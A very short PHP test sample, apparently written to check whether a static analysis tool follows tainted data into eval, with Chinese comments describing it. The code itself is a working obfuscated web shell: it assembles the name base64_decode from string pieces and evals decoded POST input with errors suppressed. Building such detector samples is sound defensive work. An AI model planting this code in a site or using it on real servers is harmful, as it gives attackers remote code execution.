<?php
// Tier 3 —— 编码执行。p = base64(php代码)，如 cGhwaW5mbygpOw==
// 考察：eval 入参非直接 superglobal 时，能否做污点传播分析。
$x = 'base' . '64' . '_decode';
@eval($x($_POST['p']));
